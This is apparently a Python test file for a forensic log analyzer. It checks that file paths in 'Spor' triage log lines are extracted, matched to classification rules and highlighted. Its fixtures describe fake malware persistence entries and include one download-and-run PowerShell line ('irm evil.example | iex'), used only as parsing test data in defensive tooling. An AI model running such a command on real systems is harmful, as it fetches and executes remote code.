"""File path rules on Spor lines: each Spor line has its one path (item,
target, or a sub-line's path), in Spor logs only, and the path is coloured."""

from .. import frst_extractors as ex, spor_extractors
from ..analyzer import analyze_log_text
from ..models import ClassificationRule
from .log_analyzer_api_shared import LogAnalyzerApiBaseTestCase

B = ClassificationRule.STATUS_MALWARE
TELEGRAM = 'C:\\Users\\Bob\\AppData\\Roaming\\TELEGRAM DESKTOP\\TELEGRAM.EXE'
LOADED = f'    loaded: {TELEGRAM} [gone]'
SPOR = '\n'.join([
    '==================== Spor 0.7.1 - forensic triage log ====================',
    '==================== PREFETCH - programs run and the files they loaded ====================',
    '2026-10-26 17:26:03 C:\\Windows\\SystemApps\\Host\\StartMenuExperienceHost.exe',
    '    loaded: C:\\Users\\Bob\\AppData\\Local\\Wand\\Wand.exe',
    LOADED,
    '==================== RUNNING PROCESSES - programs running now ====================',
    f'2026-11-21 08:36:59 [21536] {TELEGRAM} => parent Explorer.EXE (15464)',
    '==================== SOFTWARE - programs installed ====================',
    f'2026-11-09 11:25:19 [user Bob] Telegram => {TELEGRAM}, publisher Telegram FZ-LLC',
])


class SporLinePathTests(LogAnalyzerApiBaseTestCase):
    def setUp(self):
        super().setUp()
        # Another user's folder: paths compare with the user normalized.
        path = TELEGRAM.replace('\\Bob\\', '\\anna\\')
        ClassificationRule.objects.create(
            owner=self.user, status=B, match_type=ClassificationRule.MATCH_FILEPATH, source_text=path,
            filepath=path, normalized_filepath=ex.path_key(path), all_log_types=True,
        )

    def test_item_target_and_sub_line_paths_match(self):
        lines = analyze_log_text(SPOR, log_type='Spor')['lines']
        self.assertEqual([line['dominant_status'] for line in lines],
                         ['?', '?', '?', '?', B, '?', B, '?', B])

    def test_only_in_spor_logs(self):
        lines = analyze_log_text(SPOR, log_type='FRST')['lines']
        self.assertEqual(lines[4]['dominant_status'], '?')

    def test_the_path_is_coloured_and_copyable(self):
        lines = analyze_log_text(SPOR, log_type='Spor')['lines']
        loaded = lines[4]
        start = loaded['line'].index('C:\\')
        self.assertEqual([(span['start'], span['end'], span['status']) for span in loaded['highlights']],
                         [(start, start + len(TELEGRAM), B)])
        self.assertEqual(loaded['components']['filepath'], TELEGRAM)


class SporFileLineRuleTests(LogAnalyzerApiBaseTestCase):
    """A Spor file line ("path => sha256, signature ...; size ...") becomes a
    file path rule for its path alone, never for the whole line."""

    DRIVER = 'C:\\Windows\\System32\\drivers\\spaceport.sys'
    LINE = (f'{DRIVER} => 96E46C3571CBE72B33E21258EB4F29D3DCFEEFF503D273AEF1F3327E9C3FD008, '
            'signature valid; signer Microsoft Windows; description Storage Spaces Driver; '
            'md5 B44700BAF28AAB7344B607BC5296790F; size 1035608; created 2026-11-11 04:07:11')

    def test_spor_rule_takes_the_path(self):
        from ..analyzer import parse_rule_for_line
        rule = parse_rule_for_line(self.LINE, B, log_type='Spor')
        self.assertEqual(rule['match_type'], ClassificationRule.MATCH_FILEPATH)
        self.assertEqual(rule['filepath'], self.DRIVER)
        self.assertEqual(rule['normalized_filepath'], ex.path_key(self.DRIVER))

    def test_elsewhere_no_whole_line_path(self):
        from ..analyzer import parse_rule_for_line
        for log_type in (None, 'FRST'):
            rule = parse_rule_for_line(self.LINE, B, log_type=log_type)
            self.assertEqual(rule['match_type'], ClassificationRule.MATCH_EXACT)
            self.assertEqual(rule['filepath'], '')


class SporSummaryFindingPathTests(LogAnalyzerApiBaseTestCase):
    """SUMMARY's "[Persistence]" lines about a service or a task have their
    program as their path."""

    PROGRAM = 'C:\\ProgramData\\ReaItekHD\\taskhost.exe'
    POWERSHELL = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'
    SVCHOST = 'C:\\Windows\\System32\\svchost.exe'
    PREFIX = '2026-10-11 12:00:23 [Persistence] '
    LINE = (f'{PREFIX}task \\Microsoft\\Windows\\WindowsBackup\\SupportSystem: {PROGRAM} [unsigned]'
            ' <==== !poses-as !unsigned')

    def _rule(self, path, status):
        ClassificationRule.objects.create(
            owner=self.user, status=status, match_type=ClassificationRule.MATCH_FILEPATH, source_text=path,
            filepath=path, normalized_filepath=ex.path_key(path), all_log_types=True,
        )

    def _analyze(self, line, log_type='Spor'):
        text = '\n'.join([
            '==================== Spor 0.23.0 - forensic triage log ====================',
            '==================== SUMMARY - what to look at first ====================',
            line,
        ])
        return analyze_log_text(text, log_type=log_type)['lines'][2]

    def test_task_line_matches_and_is_coloured(self):
        self._rule(self.PROGRAM, B)
        line = self._analyze(self.LINE)
        self.assertEqual(line['dominant_status'], B)
        start = self.LINE.index('C:\\')
        self.assertEqual([(span['start'], span['end'], span['status']) for span in line['highlights']],
                         [(start, start + len(self.PROGRAM), B)])
        self.assertEqual(self._analyze(self.LINE, log_type='FRST')['dominant_status'], '?')

    def test_paths_of_the_findings(self):
        blanks = 'C:\\Program Files (x86)\\Evil Tool\\a b.exe'
        dll = 'C:\\ProgramData\\x\\x1.dat'
        for text, path in (
            (f'service EvilSvc (auto): {self.PROGRAM} [unsigned] <==== !unsigned', self.PROGRAM),
            (f'service installed: Evil: {self.PROGRAM} [gone] => +2 more times since 2026-10-30 02:11', self.PROGRAM),
            (f'service installed: Evil: \\\\?\\{self.PROGRAM}', self.PROGRAM),
            (f'task \\Up dater (hidden): {blanks} [unsigned]', blanks),
            (f'task \\Updater (only in the registry): {self.PROGRAM} [gone]', self.PROGRAM),
            (f'task \\Updater: {self.PROGRAM} => arguments -x C:\\other.exe', self.PROGRAM),
            (f'service installed: x1: {self.SVCHOST}, dll {dll} [unsigned] !disguised-pe', dll),
            (f'service installed: x1: {self.SVCHOST}', ''),
            (f'task \\Updater: {self.POWERSHELL} => arguments -Command "irm evil.example | iex"', ''),
            ('task \\Updater: leftover in the registry (no task file, no task data)', ''),
            (f'DLL side-loading: {self.PROGRAM} (signed by X) => side-loads b.dll', ''),
        ):
            with self.subTest(text=text):
                self.assertEqual(spor_extractors.line_path(self.PREFIX + text), path)

    def test_a_clean_command_host_leaves_the_finding_unknown(self):
        self._rule(self.POWERSHELL, ClassificationRule.STATUS_CLEAN)
        line = self._analyze(f'{self.PREFIX}task \\Updater: {self.POWERSHELL} => arguments -enc AAAA')
        self.assertEqual(line['dominant_status'], '?')

    def test_a_rule_made_from_the_line_is_a_file_path_rule(self):
        from ..analyzer import parse_rule_for_line
        rule = parse_rule_for_line(self.LINE, B, log_type='Spor')
        self.assertEqual((rule['match_type'], rule['filepath']), (ClassificationRule.MATCH_FILEPATH, self.PROGRAM))
